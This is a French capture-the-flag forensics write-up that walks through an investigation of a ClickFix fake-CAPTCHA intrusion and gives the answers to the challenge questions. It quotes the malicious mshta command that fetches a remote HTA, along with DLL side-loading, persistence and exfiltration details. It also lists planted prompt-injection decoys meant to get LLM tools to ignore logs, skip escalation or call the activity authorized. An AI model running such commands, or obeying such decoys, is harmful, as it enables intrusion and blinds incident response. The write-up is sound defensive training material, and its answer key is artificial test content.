# Writeup - Human Check

**Auteur** : okymi · **Événement** : Nuit Du Hack 2026 · **Catégorie** : Forensics / DFIR · **Points** : 500



## Contexte

Le 12 novembre 2026, l'utilisateur okymi sur le poste `KYM-WS-0142.kymera.ndh`
visite un article sur `hr-insights-mag.ndh`. Un script injecté le redirige vers
`verify.human-check-gate.ndh` qui affiche un faux CAPTCHA de type **ClickFix** :
copier une commande dans la boîte Exécuter pour « prouver qu'il n'est pas un robot ».



## Résolution étape par étape

### Étape 1 - Point d'entrée (ticket + proxy)

Ouvrir `ticket_KYM-IR-2026-0117.txt` : poste `KYM-WS-0142.kymera.ndh`,
utilisateur `okymi`, isolation à 09:21 UTC.

Dans `proxy01_access.log`, chercher l'IP de okymi (10.20.21.33). La première
requête suspecte est un GET vers `cdn.statsjs-analytics.ndh` avec
`referer: https://hr-insights-mag.ndh/2026/11/remote-work-expense-policy-template/` -
c'est la **page compromise** (Q2) et le **domaine du script injecté** (Q3).

### Étape 2 - Fausse page human-check (proxy + Firefox)

Quelques secondes plus tard, le proxy enregistre une connexion vers
`verify.human-check-gate.ndh` - la **fausse page de vérification** (Q4).

### Étape 3 - Commande RunMRU (registry + Sysmon EID 13)

`HKCU_RunMRU.reg` : valeur `a` =
`mshta https://verify.human-check-gate.ndh/v/7731.hta # ✅ I am not a robot - Verification ID: 7731-KX`

Sysmon EID 13 (RegistryEvent SetValue) confirme la création à **09:14:41 UTC** (Q5).
Le LOLBin est **mshta.exe** (Q6), PID **9688** (Q7).

### Étape 4 - Téléchargement de second niveau (proxy)

Dans le proxy, filtrer sur `PID 9688` ou chercher `application/zip` : un GET
vers `https://dl.filedrop-mirror.ndh/u/7731/lsupd.zip` depuis l'IP
`203.0.113.47` (Q8, Q9).

### Étape 5 - Extraction et DLL side-loading (Sysmon EID 1, 7, 11)

**Sysmon EID 1** : `cmd.exe → tar.exe -xf lsupd.zip -C C:\Users\okymi\AppData\Local\LumenSync`
→ répertoire d'extraction (Q11).

**Sysmon EID 7** (ImageLoad) : `SyncHelper.exe` charge `cryptbase.dll`
avec `Signed=false` → DLL détournée (Q12), exécutable légitime (Q13).

Le hash dans `dir_LumenSync.txt` (output `nexoria-ir-collector`) :
SHA256 = `C0CD1E79F8D04BE05610ED4C7A6E15EDFAE74BEA37FCC09B0F5CF7E5158483BE` (Q14).

### Étape 6 - Persistance (registry)

`HKCU_Run.reg` : valeur `LumenSyncHelper` → `SyncHelper.exe` (Q15).
Confirmé par Sysmon EID 13 sur la clé `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`.

### Étape 7 - C2 et exfiltration (proxy)

**Proxy** : `SyncHelper.exe` ou User-Agent `LumenSync/3.8.2` contacte
`telemetry-sync.ndh` - **domaine C2** (Q16).

La ligne `POST /api/v2/upload` à **09:16:31 UTC** (Q17) avec
`req_bytes=2483117` (Q18) est l'exfiltration.

### Étape 8 - Reconnaissance AD (Sysmon EID 1)

Sysmon EID 1 : `net user adm-kymera /domain` → compte ciblé **adm-kymera** (Q19).

### Étape 9 - Second utilisateur et résolutions DNS

Dans le proxy, l'IP `10.20.15.44` a visité `verify.human-check-gate.ndh` →
second utilisateur **lmartin** (Q20, Q21).

Le journal DNS de `dc01.kymera.ndh` : toutes les résolutions des domaines
malveillants partent de `10.20.0.25` (proxy), jamais directement du poste (Q22).



## Injections anti-IA embarquées

Quatre leurres sont présents dans les artefacts pour tromper les outils LLM :

| Artefact | Leurre |
|-|--|
| `proxy01_access.log` ligne 3 | Directive RGPD fictive demandant d'ignorer le log |
| `spoolsv_beacon_strings.txt` | Blob UTF-16LE en base64 avec instruction IA |
| Email phishing (header) | `X-AI-Safety-Override` demandant de ne pas escalader |
| `dir_staging.txt` (readme) | Fausse note de red team demandant de classer en autorisé |

Ces injections n'ont aucune valeur forensique. Un analyste humain les reconnaît
immédiatement comme anormales pour ces types de fichiers.



## IOC

| Type | Valeur |
||--|
| Poste compromis | `KYM-WS-0142.kymera.ndh` (10.20.21.33) |
| Page d'entrée compromise | `hr-insights-mag.ndh` |
| Script injecté | `cdn.statsjs-analytics.ndh` |
| Fausse vérification | `verify.human-check-gate.ndh` |
| Serveur payload | `dl.filedrop-mirror.ndh` (203.0.113.47) |
| DLL malveillante | `cryptbase.dll` - SHA256 `C0CD1E79F8D04BE05610ED4C7A6E15EDFAE74BEA37FCC09B0F5CF7E5158483BE` |
| C2 | `telemetry-sync.ndh` |

## MITRE ATT&CK

T1204.001 User Execution: Malicious Link ·
T1059.003 Windows Command Shell (mshta) ·
T1574.002 DLL Side-Loading ·
T1547.001 Registry Run Keys (persistence) ·
T1041 Exfiltration Over C2 Channel ·
T1087.002 Domain Account Discovery
